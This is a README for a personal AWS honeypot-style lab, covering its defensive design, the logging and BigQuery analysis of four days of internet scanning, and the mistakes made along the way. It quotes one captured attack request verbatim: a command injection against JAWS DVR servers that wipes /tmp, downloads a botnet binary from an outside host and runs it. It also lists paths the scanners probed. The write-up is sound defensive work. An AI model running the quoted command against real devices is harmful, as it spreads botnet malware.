# 🚪 Who's knocking?

**I built a small 3-tier app on AWS with Terraform, left its front door open to the internet for 4 days, and analysed every knock in Google BigQuery.**

Within 80 minutes of getting a public IP, the first bot arrived. By the end, **12,964 different IP addresses** had tried to get in. **89% were stopped at the door.** Nobody got through.

![Architecture](docs/architecture.png)

**Stack:** AWS (VPC, EC2, RDS Postgres, S3, CloudWatch, SNS, IAM, EC2 Instance Connect Endpoint) · Terraform · nginx · Python · Google BigQuery + Data Transfer Service

---

## In numbers

| | |
|---|---|
| Time until the first bot | **~80 minutes** |
| Unique IP addresses that knocked | **12,964** (≈3,000 a day) |
| Outside connections blocked by security groups | **84,344 of 94,630 (89%)** |
| SSH login attempts | **940**, on a server with **no public SSH** |
| Real alerts fired | **1** (and zero false alarms) |
| Resources built with Terraform | **50**, all destroyed at the end |
| Total AWS cost | **~£3** after 6 days <!-- update with final bill --> |

---

## What I built

A deliberately tiny guestbook app, built like a real one:

- **Frontend (public subnet):** nginx on EC2. The *only* public IP in the whole build. It serves the page and passes `/api/` requests inward. This is also the honeypot.
- **API (private subnet):** a small Python service on EC2. No public IP and no route to the internet.
- **Database (private subnet):** RDS Postgres 17, encrypted. It can answer queries but can never start a connection.
- **Logging:** VPC Flow Logs record *every* connection attempt (accepted and rejected) to S3. nginx logs capture what each visitor asked for.
- **Alerting:** rejected traffic is copied to CloudWatch. An alarm emails me when more than 200 connections are rejected in 5 minutes.
- **Analysis:** BigQuery pulls both log sources across clouds from S3, and 7 SQL views turn 138,290 raw records into answers.

---

## Security design decisions

### 1. Only one door: port 80
**Decision:** The frontend's security group allows HTTP (80) from anyone, and nothing else from the internet.
**Why:** Every open port is something to attack. The app only needs to serve a web page.
**Proof:** 84,344 attempts on other ports (SSH, Telnet, RDP, HTTPS…) were silently dropped.

![Frontend security group inbound rules](docs/screenshots/sg-frontend-inbound.png)


### 2. No NAT gateway: a private corridor to S3 instead
**Decision:** The API's private subnet gets an **S3 gateway endpoint**, not a NAT gateway.
**Why:** The API only needed two Amazon Linux packages (`postgresql16`, `python3-psycopg2`), and AWS hosts those repos in S3. A NAT gateway would have opened a path to the *entire* internet and cost ~$30+/month just to exist. The gateway endpoint is free. It adds one line to the route table: *"traffic for S3 → this corridor"*. (If you know GCP, it's the same idea as Private Google Access.)
**Proof:** `curl google.com` from the API times out; `dnf install postgresql16` works.
**Side effect I liked:** the API couldn't install anything from PyPI, so I wrote it with Python's standard library. Less supply-chain risk, and a hacked server can't download tools from the internet.

### 3. SSH with no public IP, no bastion and no SSH keys
**Decision:** I reach servers through an **EC2 Instance Connect Endpoint**, never through a public SSH port.

<details><summary>How my laptop reaches a server with no public IP</summary>

When I run `aws ec2-instance-connect ssh`, the CLI calls the Instance Connect service and AWS checks **who I am** (my AWS login session with MFA). The endpoint has a network interface *inside* my private subnet, so AWS passes my connection to it over its own network, not the public internet. The endpoint then opens the SSH connection to the server on port 22.

Two security group rules make this work:
- `wk-eic` **outbound:** port 22 to `10.20.0.0/16` only
- `wk-api` / `wk-frontend` **inbound:** port 22 only **from the `wk-eic` security group**

Think of it as a security desk *inside* the building: you show your ID (IAM) at the desk, and the desk walks you to the room. From the street, port 22 is just a wall, which is what the 940 SSH attempts hit.
</details>

### 4. Rules point at security groups, not IP addresses
**Decision:** Every rule *between my own servers* references a security group (e.g. "8080 from `wk-frontend`") instead of an IP.
**Why:** Servers get replaced and IPs change (mine did!). A rule that says *"members of this group"* survives replacements and scales automatically.

### 5. The database can answer, but never call out
**Decision:** `wk-db` has **no outbound rules at all**.
**Why:** It still sends query results back to the API, because AWS security groups are **stateful**: a reply to a connection the API started is allowed automatically. What the DB *can't* do is start a connection. Even if it were compromised, it couldn't phone home.

### 6. Least privilege at every layer
| Layer | What it can do | What it can't |
|---|---|---|
| Network | API accepts 8080 only from the frontend | Nothing else can reach it |
| Database | App user: `SELECT` + `INSERT` only | `DELETE` → *permission denied* (tested) |
| OS | API runs as its own user under systemd sandboxing (`NoNewPrivileges`, `ProtectSystem=strict`) | Write outside its own folders |
| IAM | Frontend role: upload to `nginx/*` only | List or read the bucket |
| Cross-cloud | BigQuery's AWS key: read this one bucket only | Anything else in the account; key deleted after use |

### 7. IMDSv2 required on every server
**Decision:** Both servers *require* IMDSv2 for the instance metadata service (where a server gets its IAM credentials).
**Why:** With IMDSv2, a server must first send a **PUT** to get a session token, then attach that token as a header to every metadata request. A typical SSRF bug can only make an app send a simple GET, so it can't complete the PUT step. That gap is how the **Capital One breach (2019)** happened: SSRF → old IMDSv1 → stolen IAM credentials → S3 data.

### 8. Secrets never touch code
- The RDS admin password is generated and stored by **Secrets Manager** (not in Terraform files or state).
- My alert email lives in a git-ignored `terraform.tfvars`.
- BigQuery's AWS access key was created with the CLI, **not Terraform**, so the secret never landed in `tfstate`. It was deleted the day the transfer finished.

---

## What the bots did

### The doors they tried
Top ports rejected by my security groups (from VPC Flow Logs, analysed in BigQuery):

| Port | What it is | Attempts | Unique IPs |
|---|---|---|---|
| 0 | ICMP ping ("anyone home?") | 1,395 | 564 |
| 443 | HTTPS (I never opened it) | 748 | 493 |
| 22 | SSH | 711 | 359 |
| 23 | Telnet (IoT botnets) | 700 | 373 |
| 8080 | Alternate web / admin panels | 432 | 283 |
| 3389 | RDP (Windows remote desktop) | 404 | 211 |
| 5060 | SIP / VoIP (toll fraud) | 354 | 137 |
| 34567 | DVR / CCTV recorders | 238 | **26** |
| 8443 | Alternate HTTPS / admin | 237 | 196 |
| 2222 | Alternate SSH | 229 | 125 |

Port 34567 stands out: **238 attempts from only 26 IPs**. That's a small group of very persistent attackers, which is a botnet signature.

### What they asked for
nginx logs show what each visitor actually requested. **Every request got a 400 or 404**, because there was nothing there to find:

- `/.env`: 5 different IPs hunting for files where developers keep passwords and keys
- `/.git/config`: looking for leaked source code
- `/hudson`, `/actuator/health`, `/cgi-bin/webapi`: Jenkins, Spring Boot and camera admin panels
- `web.zip`, `db.zip`, `backup.sql.zip`: guessing backup file names
- `/boaform/...`: router login pages, from the same IP **every ~20 minutes** (a bot on a timer)
- ScreenConnect installer downloads: remote-access tools attackers love
- Cisco `/+CSCOE+/` and Fortinet `/remote/login`: a crawler mapping VPN login portals
- A **Mozi botnet** Netgear command injection (`setup.cgi`)
- TLS handshakes and an RDP probe (`mstshash=zgrab`) sent to plain HTTP: scanners throw every protocol at every port

### One campaign, caught by two sensors
nginx caught this request:
```
/shell?cd /tmp; rm -rf *; wget 102.220.163[.]30/jaws; sh /tmp/jaws
```
It's a command injection against the **JAWS web server built into cheap DVR/CCTV recorders**. If it had worked, it would have wiped `/tmp`, downloaded a botnet binary and run it. At the same time, the flow logs showed the persistent knocking on **port 34567, the DVR port**. Two independent sensors, one campaign: someone was hunting CCTV recorders.

### Polite scanners feed rude ones
Many visitors announced themselves: **Censys, Palo Alto Cortex Xpanse, InternetMeasurement**. When I joined flow logs with nginx logs (`v_scanned_then_browsed`), most IPs that both port-scanned *and* browsed me belonged to Palo Alto Xpanse. These scanners map the whole internet for research and security products, and attackers use the same kind of maps.

Censys even **fingerprinted my server as nginx from the default 404 page's logo**, despite `server_tokens off`. Lesson: hide the version, *and* replace the default error pages.

---

## The alert: 85 ports in 28 seconds

My CloudWatch alarm fires when more than **200 connections are rejected in 5 minutes**. Normal background noise sat at **40-100**. In 4 days, it fired **once**:

![CloudWatch alarm graph](docs/screenshots/cloudwatch-alarm.png)


I investigated the window in BigQuery:

```sql
SELECT source_ip, COUNT(*) AS flows, COUNT(DISTINCT dstport) AS ports_tried,
       MIN(seen_at) AS first_seen, MAX(seen_at) AS last_seen
FROM whos_knocking.v_external_flows
WHERE action = 'REJECT'
  AND seen_at BETWEEN '2026-12-11 04:30:00' AND '2026-12-11 05:00:00'
GROUP BY source_ip ORDER BY flows DESC LIMIT 10;
```

**Answer:** one IP tried **85 different ports in 28 seconds** (04:52:37 → 04:53:05 UTC), a classic **vertical port scan**. BigQuery also confirmed 04:00-05:00 UTC on 11 Dec was the busiest hour of the whole run. **The alarm and the data agreed:** one real alert, zero false alarms.

![BigQuery investigation](docs/screenshots/bigquery-alert-triage.png)


---

## Analysing it in BigQuery

AWS logs, Google analysis:

1. **BigQuery Data Transfer Service** pulled the Parquet flow logs and nginx logs straight from S3.
2. It authenticated with an AWS IAM user that could **only list and read this one bucket**. The key was created outside Terraform and deleted after the transfer.
3. Seven views (`bigquery/views.sql`) turn raw logs into answers:

| View | Question it answers |
|---|---|
| `v_external_flows` | Outsiders only, in readable form |
| `v_ports_tried` | Which doors did they try? |
| `v_top_sources` | Who knocked the most? |
| `v_hourly` | When were they busiest? |
| `v_nginx` | Raw nginx lines parsed with regex |
| `v_paths_hunted` | What were they looking for? |
| `v_scanned_then_browsed` | Same IP on both sensors (the join) |

The whole analysis processed a few MB, well inside BigQuery's free tier.

---

## What broke and how I fixed it

### The big one: one `terraform apply` silently replaced both servers
On day 4 I applied a small monitoring change. Without my noticing, the plan **replaced both EC2 instances**. My AMI lookup used `most_recent = true`, AWS had published a newer Amazon Linux image, and changing a server's image forces Terraform to destroy and recreate it.

**What it cost:**
- **Frontend:** lost 3 days of nginx logs, and its public IP changed (no Elastic IP). At 1am I thought I'd been hacked because the site timed out. It was just the old address.
- **API:** lost everything I'd installed by hand, so the guestbook returned **502** for 3 days. Nobody noticed, because my monitoring watched for *attacks*, not *health*. EC2 kept reporting "3/3 checks passed" the whole time, because it checks the machine, not the app.

![Instances showing 3/3 checks passed](docs/screenshots/instances.png)


- **Database and flow logs:** untouched, so no data loss where it mattered.

**How I caught it:** the next day, a plan said **"2 to destroy"** when I expected 0. I stopped, read the plan, and found `ami → forces replacement`.

**What I changed / would change:**
- Read every plan for `destroy` before typing `yes`
- `lifecycle { ignore_changes = [ami] }` (or pin the AMI ID)
- Put server setup in code (user data / Ansible), never by hand
- Ship logs off the server from day one, not at the end
- Alarm on **health** (`/api/health`), not just on attacks
- Use an Elastic IP or DNS name for anything people connect to

### Smaller breaks (each one taught me something)
| What happened | Cause | Fix |
|---|---|---|
| `could not translate host name` | I left the `<db_endpoint>` placeholder in the command from claude | Use real values / shell variables |
| psql syntax error | Missing `;` | Learned `\r` and `\q` the hard way |
| API crash loop (`SyntaxError`) | My paste dropped line 1 of `app.py` | `journalctl`, fix, `systemctl reset-failed` |
| API says "database unavailable" | systemd `ProtectHome=true` blocked libpq from reading its home folder | `ProtectHome=tmpfs` |
| BigQuery transfer: `bigquery.jobs.create` denied | Google's transfer service agent had no role in my new project | Granted `roles/bigquerydatatransfer.serviceAgent` |
| `gcloud` errors everywhere | Cloud Shell still pointed at a deleted project | `gcloud config set project` |
| SSH hangs forever | I tried plain `ssh` to the public IP | That's the security group working. Use Instance Connect |

---

## What I learned

- **A gateway endpoint isn't a box, it's a route.** It clicked when I realised it's AWS's version of GCP's Private Google Access.
- **Arrows in a security diagram show who *starts* the conversation.** Data flows both ways, but stateful security groups only need to allow the first direction.
- **Silent drops look different from closed ports.** Security groups don't reply, so scanners like nmap see "filtered", not "closed".
- **The internet finds you in minutes, not days**, and most of it is automated, patient and boring. That's exactly why defaults matter.
- **Breaking things is the best teacher.** Every row in the table above is something I'll check first next time.

---

## Cost
Built and run on a real (non-free-tier) AWS account. Total: **~£3 after 6 days**.
The biggest savings: **no NAT gateway**, `t4g.micro` (ARM) instances, short log retention, and `terraform destroy` as soon as I was done.

## What I'd do next
- HTTPS on 443 with a certificate (port 80 only was a lab shortcut)
- Custom nginx error pages, so I can't be fingerprinted by a logo
- Health-check alarm on `/api/health`
- `sslmode=verify-full` with the RDS CA bundle, or IAM database authentication
- CI/CD: `terraform plan` on every pull request, so "2 to destroy" is caught in review

---

## Repo layout
```
terraform/   network, security groups, endpoints, RDS, EC2, logging, monitoring
api/         app.py + systemd unit
db/          roles.sql (least-privilege app user)
bigquery/    views.sql
docs/        diagram, screenshots
```

*Built by Princess Okafor · December 2026*
